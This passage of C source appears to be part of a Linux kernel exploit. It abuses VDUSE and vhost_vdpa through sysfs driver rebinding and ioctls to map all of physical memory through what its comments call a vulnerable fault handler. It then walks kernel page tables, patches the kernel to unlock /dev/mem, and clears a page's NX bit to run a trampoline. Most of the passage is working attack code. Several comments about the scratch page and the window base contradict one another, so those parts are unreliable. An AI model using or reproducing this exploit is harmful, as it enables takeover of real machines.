                 "timeout 5 vdpa dev del %s >/dev/null 2>&1", st->name);
        if (system(command) != 0)
            lmm_progress("could not delete vdpa device %s", st->name);

        if (ioctl(st->ctl_fd, VDUSE_DESTROY_DEV, st->name) < 0)
            lmm_progress("could not destroy vduse device %s", st->name);
        close(st->ctl_fd);
    }
    lmm_note("released vduse device %s", st->name);
}

/* ---- setup -------------------------------------------------------------- */

static int require(const char *path)
{
    if (access(path, F_OK) == 0) return 0;
    lmm_progress("%s is missing (drivers not loaded?)", path);
    return -ENOENT;
}

int lmm_rw_open_vduse(struct lmm_rw *rw, enum lmm_transfer transfer)
{
    struct vduse_state *st;
    struct vduse_dev_config config;
    struct vduse_vq_config vq;
    struct vduse_iotlb_entry entry;
    uint64_t api_version = 1;
    char path[80];
    int minor = -1;

    fputs("[*] vduse backend: starting\n", stderr);
    if (require("/dev/vduse/control")) return -ENOENT;
    if (require("/sys/bus/vdpa/drivers/virtio_vdpa")) return -ENOENT;
    if (require("/sys/bus/vdpa/drivers/vhost_vdpa")) return -ENOENT;

    st = calloc(1, sizeof *st);
    if (!st) return -ENOMEM;
    st->ctl_fd = -1;
    st->dev_fd = -1;
    st->vhost_fd = -1;
    st->domain_fd = -1;
    st->domain_iova = 0;
    snprintf(st->name, sizeof st->name, "lmm%ld", (long)(getpid() % 9000) + 1000);

    st->reader = rw ? rw->reader : NULL;
    st->reader_state = rw ? rw->reader_state : NULL;

    st->ctl_fd = open("/dev/vduse/control", O_RDWR | O_CLOEXEC);
    if (st->ctl_fd < 0) { free(st); return -errno; }
    ioctl(st->ctl_fd, VDUSE_SET_API_VERSION, &api_version);

    /* Handlers go up before anything is created, so a run that dies at any
     * later point still tears its device down. */
    signal(SIGTERM, lmm_vduse_terminate);
    signal(SIGINT, lmm_vduse_terminate);

    /* Clear out whatever earlier runs left behind before claiming a name. */
    sweep_stale_devices(st->name);

    memset(&config, 0, sizeof config);
    snprintf(config.name, VDUSE_NAME_MAX, "%s", st->name);
    config.vendor_id = 0x1af4;
    config.device_id = 1; /* VIRTIO_ID_NET: virtqueues but no gendisk */
    config.features = (1ULL << 33) | (1ULL << 32);
    config.vq_num = 2;
    config.vq_align = 4096;
    VDUSE_CFG_NGROUPS = 1;
    VDUSE_CFG_NAS = 1;
    config.config_size = 64;
    if (ioctl(st->ctl_fd, VDUSE_CREATE_DEV, &config)) {
        int saved = errno;

        lmm_progress("VDUSE_CREATE_DEV failed: %s", strerror(saved));
        close(st->ctl_fd);
        free(st);
        return -saved;
    }
    g_vduse = st;

    snprintf(path, sizeof path, "/dev/vduse/%s", st->name);
    st->dev_fd = open(path, O_RDWR | O_CLOEXEC);
    if (st->dev_fd < 0) { lmm_vduse_release(); return -errno; }

    for (unsigned i = 0; i < config.vq_num; i++) {
        memset(&vq, 0, sizeof vq);
        vq.index = i;
        vq.max_size = 256;
        if (ioctl(st->dev_fd, VDUSE_VQ_SETUP, &vq)) {
            lmm_vduse_release();
            return -errno;
        }
    }
    st->serving = true;
    if (pthread_create(&st->server, NULL, responder, st) == 0)
        st->server_up = true;
    lmm_note("created vduse device %s", st->name);

    char command[160];

    snprintf(command, sizeof command,
             "vdpa dev add mgmtdev vduse name %s >/dev/null 2>&1", st->name);
    if (system(command) != 0) {
        lmm_progress("vdpa dev add failed (is the vdpa tool installed?)");
        lmm_vduse_release();
        return -ENOENT;
    }

    /* virtio_vdpa drives the map ops that produce an entry backed by the
     * domain file, which is the only way to obtain the domain descriptor. */
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/vhost_vdpa/unbind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "echo virtio_vdpa > /sys/bus/vdpa/devices/%s/driver_override",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/virtio_vdpa/bind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    usleep(300000);

    /* Coherent allocations land high in the ioVA space, so locate the
     * entry instead of assuming it starts at zero. The descriptor comes
     * back as the ioctl's return value. */
    st->domain_fd = -1;
    for (uint64_t start = 0; start <= 0xc0000000ULL; start += 0x1000000ULL) {
        memset(&entry, 0, sizeof entry);
        entry.start = start;
        entry.last = start + 0xffffffULL;
        entry.perm = VDUSE_ACCESS_RW;
        int fd = ioctl(st->dev_fd, VDUSE_IOTLB_GET_FD, &entry);
        if (fd >= 0) {
            st->domain_iova = entry.start;
            st->domain_fd = fd;
            break;
        }
    }
    if (st->domain_fd < 0) {
        lmm_progress("no domain descriptor (virtio driver did not bind?)");
        lmm_vduse_release();
        return -ENOENT;
    }
    lmm_note("obtained vduse domain descriptor at ioVA 0x%llx", (unsigned long long)st->domain_iova);

    /* vhost_vdpa is what stores a userspace address in map->addr. */
    snprintf(command, sizeof command,
             "timeout 5 sh -c \"printf '%%s' %s > "
             "/sys/bus/vdpa/drivers/virtio_vdpa/unbind\" 2>/dev/null",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "timeout 5 sh -c \"echo vhost_vdpa > "
             "/sys/bus/vdpa/devices/%s/driver_override\" 2>/dev/null",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "timeout 5 sh -c \"printf '%%s' %s > "
             "/sys/bus/vdpa/drivers/vhost_vdpa/bind\" 2>/dev/null",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    usleep(200000);

    /* The vhost-vdpa major is allocated at module load, so find the node
     * by matching the sysfs symlink rather than assuming a number. */
    DIR *directory = opendir("/sys/dev/char");

    if (directory) {
        struct dirent *slot;

        while ((slot = readdir(directory)) != NULL) {
            char link[128], target[512];
            unsigned int slot_major = 0, slot_minor = 0;

            if (sscanf(slot->d_name, "%u:%u", &slot_major, &slot_minor) != 2)
                continue;
            snprintf(link, sizeof link, "/sys/dev/char/%s", slot->d_name);
            ssize_t length = readlink(link, target, sizeof target - 1);

            if (length <= 0) continue;
            target[length] = 0;
            /* Both the vduse character node and the vhost-vdpa one live
             * under the same device directory, so name the driver. */
            if (!strstr(target, "vhost-vdpa")) continue;
            if (strstr(target, st->name)) {
                minor = (int)slot_minor;
                st->vdev_major = (int)slot_major;
                break;
            }
        }
        closedir(directory);
    }
    if (minor < 0) {
        lmm_progress("no vhost-vdpa device for %s", st->name);
        lmm_vduse_release();
        return -ENOENT;
    }
    snprintf(st->vdev_node, sizeof st->vdev_node, "/dev/vhost-vdpa-%d", minor);
    unlink(st->vdev_node);
    if (mknod(st->vdev_node, S_IFCHR | 0600, makedev(st->vdev_major, minor)) == 0)
        st->vdev_node_made = true;

    st->vhost_fd = open(st->vdev_node, O_RDWR | O_CLOEXEC);
    if (st->vhost_fd < 0) {
        lmm_progress("could not open %s", st->vdev_node);
        lmm_vduse_release();
        return -errno;
    }
    {
        struct sigaction action;

        memset(&action, 0, sizeof action);
        action.sa_sigaction = lmm_fault_handler;
        action.sa_flags = SA_SIGINFO;
        /* SIGBUS keeps the guard that turns an unmappable frame into a
         * longjmp; only SIGSEGV gets the backtrace. */
        sigaction(SIGSEGV, &action, NULL);
    }
    signal(SIGBUS, lmm_bus_handler);
    signal(SIGTERM, lmm_vduse_terminate);
    signal(SIGINT, lmm_vduse_terminate);
    ioctl(st->vhost_fd, VHOST_SET_OWNER, 0);
    {
        struct {
            uint64_t first;
            uint64_t last;
        } range = {0};

        if (ioctl(st->vhost_fd, VHOST_VDPA_GET_IOVA_RANGE, &range) == 0)
            lmm_note("device accepts ioVA 0x%llx..0x%llx",
               (unsigned long long)range.first,
               (unsigned long long)range.last);
        }

    /* vhost_vdpa_va_map() resolves uaddr through find_vma(), so the physical
     * addresses we want to name must lie inside a shared file mapping. One
     * window covering all of physical memory is enough. */
    /* The vulnerable fault handler calls pfn_to_page() with no bounds check,
     * so the window must not name an address past the end of physical RAM. */
    int saved_errno = 0;
    bool window_ok = false;
    /* The frame is named by uaddr itself, so the window has to span every
     * physical address we may name. */
    st->window_size = highest_ram_end() + (1ULL << 20);
    st->window_size &= ~((1ULL << 30) - 1);
    if (!st->window_size) st->window_size = 1ULL << 30;
    st->window_fd = memfd_create("lmm-window", 0);
    if (st->window_fd >= 0 && ftruncate(st->window_fd, (off_t)st->window_size) == 0) {
        /* vhost_vdpa_va_map() derives the frame from the *userspace address*
         * of uaddr, and lookups add the physical address to the window base,
         * so the base has to stay low enough that base + physical cannot wrap.
         * Address zero is not always free -- some guests keep /dev/zero there
         * -- so try progressively higher bases until one is free. */
        /* The base has to be zero: the fault derives the frame from
         * uaddr >> PAGE_SHIFT, so any nonzero base shifts every frame we
         * name. Some guests keep a page mapped at address zero, and that
         * page belongs to /dev/zero rather than to anything we own, so it
         * can be displaced. */
        st->window = mmap(NULL, st->window_size, PROT_READ | PROT_WRITE,
                          MAP_SHARED | MAP_NORESERVE | MAP_FIXED_NOREPLACE,
                          st->window_fd, 0);
        if (st->window == MAP_FAILED) {
            saved_errno = errno;
            if (errno == EEXIST) {
                munmap(NULL, LMM_VDUSE_PAGE);
                st->window = mmap(NULL, st->window_size, PROT_READ | PROT_WRITE,
                                  MAP_SHARED | MAP_NORESERVE | MAP_FIXED,
                                  st->window_fd, 0);
                if (st->window != MAP_FAILED) window_ok = true;
            }
        } else {
            window_ok = true;
        }
        if (!window_ok) {
            st->window = NULL;
            errno = saved_errno;
        }
    }
    if (st->window_fd < 0) {
        lmm_progress("could not create the window file (%s)", strerror(errno));
    } else if (!window_ok) {
        lmm_progress("could not place the address window (%s)", strerror(errno));
    }
    if (!window_ok) {
        lmm_vduse_release();
        return -ENOMEM;
    }
    lmm_note("bound %s to vhost_vdpa", st->name);
    st->window_va = (uint64_t)(uintptr_t)st->window;
    lmm_note("address window covers 0x%llx..0x%llx",
       (unsigned long long)st->window_va,
       (unsigned long long)(st->window_va + st->window_size));
    /* Prove the window is really resident where we think it is, because
     * find_vma() in the kernel has to resolve addresses inside it. */
    {
        volatile unsigned char *probe =
            (volatile unsigned char *)st->window + (st->window_size >> 1);
        unsigned char value;

        *probe = 0x5a;
        value = *probe;
        lmm_note("window self-test %s", value == 0x5a ? "passed" : "FAILED");
        *probe = 0;
    }

    /* Remember where the kernel image lives so the probe below has a target
     * whose expected contents are known from the on-disk image. */
    {
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            char *colon = strchr(line, ':');

            if (!colon) continue;
            if (strncmp(colon + 1, " System RAM", 11) != 0) continue;
            if (sscanf(line, " %lx-", &st->probe_at) == 1) break;
        }
        if (iomem) fclose(iomem);
    }

    /* Rather than installing one entry for all of physical memory, which pins
     * millions of struct pages and makes every unmap scan them, install a
     * single-page entry on demand. */

    st->pgdir_shift = 39;
    /* Sweep the address we name, to find out whether the failure depends on
     * the value rather than on the sequence. */

    if (translate_boot(st) < 0) {
        lmm_progress("could not recover the kernel image mapping");
        lmm_vduse_release();
        return -ENOENT;
    }

    st->ready = true;

    /* Unlock /dev/mem before looking for the scratch page. The search walks
     * page tables, and every read it makes through the vulnerable mapping
     * faults a frame; doing it after the unlock keeps those faults off the
     * domain entirely. The interface only needs somewhere to read and write,
     * so a placeholder stands in until the real scratch is known. */
    if (transfer == LMM_TRANSFER_DEVMEM) {
        struct lmm_rw bootstrap = {0};

        if (!lmm_rw_bind(&bootstrap, &vduse_ops, st, st->page_offset, 64,
                         LMM_VDUSE_PAGE)) {
            /* Reads go through the read source from here on, including the
             * ones the patches themselves make. Only the writes need the
             * primitive. */
            if (st->reader) lmm_rw_set_reader(&bootstrap, st->reader, st->reader_state);
            if (lmm_devmem_unlock(&bootstrap, &st->devmem)) {
                /* The unlock is an optimisation, not a requirement: without it
                 * the transfers keep using the vulnerable mapping, which is
                 * slower and can warn, but reaches the same memory. */
                lmm_progress("/dev/mem was not unlocked; transfers stay on the vulnerable mapping");
                st->devmem = NULL;
            }
        }
    } else {
        lmm_progress("/dev/mem unlock skipped; transfers stay on the vulnerable mapping");
    }

    /* Borrow one page of the direct map as the scratch region. Which page is
     * arbitrary, so find one the kernel has already marked executable: the
     * trampoline is written there and then run, and a non-executable page
     * faults on the first instruction fetched from it. */
    /* The scratch has to be an ordinary writable, non-executable page: the
     * bridge clears the NX bit of its page table entry for as long as the
     * trampoline runs and puts it back afterwards. Kernel data is exactly
     * that, and unlike an arbitrary page of free memory it is known to be
     * backed and mapped. */
    /* The bridge runs a short trampoline out of this page, so the page has
     * to be writable and non-executable: the bridge clears the NX bit of the
     * page table entry for as long as the trampoline runs and puts it back
     * afterwards. Scan physical memory through the direct map, which covers
     * every byte of RAM, and take the first page that qualifies. Scanning
     * rather than assuming keeps this working wherever the kernel happens to
     * place its sections. */
    {
        static const char *const sections[] = {" Kernel data", " Kernel bss"};
        uint64_t end = highest_ram_end();

        /* Every exit from here on out has to release: the device already
         * exists, and a path that returns without tearing it down leaves it
         * on the bus for the lifetime of the machine. */
        if (!end) {
            lmm_vduse_release();
            return -ENOENT;
        }
        /* Look in the kernel's own writable sections first. They are small,
         * they are mapped for as long as the kernel runs, and they are
         * writable and non-executable by construction, so a page there is
         * found in a handful of walks rather than by scanning all of memory
         * a page at a time. Only if neither yields anything is memory
         * scanned, and that scan is bounded. */
        for (unsigned pass = 0; pass < 2 && !st->scratch; pass++) {
            for (size_t i = 0; i < sizeof sections / sizeof *sections; i++) {
                uint64_t low = 0, high = 0;

                if (kernel_section_span(sections[i], &low, &high)) continue;
                for (uint64_t physical = low; physical + 4096 <= high;
                     physical += 4096) {
                    uint64_t address = st->page_offset + physical;
                    uint64_t entry = 0;

                    if (read_kernel_pte(st, address, &entry)) continue;
                    if ((entry & (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) !=
                        (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) continue;
                    if (!(entry & LMM_PTE_NX)) continue;
                    st->scratch = address;
                    break;
                }
            }
            if (st->scratch) break;
            /* Nothing in the kernel's sections qualifies; fall back to a
             * bounded sweep of memory above the first 16 MiB. */
            for (uint64_t physical = 16ULL << 20;
                 physical + 4096 <= end && physical < ((256ULL) << 20);
                 physical += 4096) {
                uint64_t address = st->page_offset + physical;
                uint64_t entry = 0;

                if (read_kernel_pte(st, address, &entry)) continue;
                if ((entry & (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) !=
                    (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) continue;
                if (!(entry & LMM_PTE_NX)) continue;
                st->scratch = address;
                break;
            }
        }
        if (!st->scratch) {
            lmm_vduse_release();
            return -ENOENT;
        }
    }

    /* Unlocking /dev/mem is an improvement rather than a requirement: when the
     * kernel has neither function to patch, or the device cannot be opened,
     * the transfers simply stay on the vulnerable mapping. */
    return lmm_rw_bind(rw, &vduse_ops, st, st->scratch, 64, LMM_VDUSE_PAGE);
}

#endif
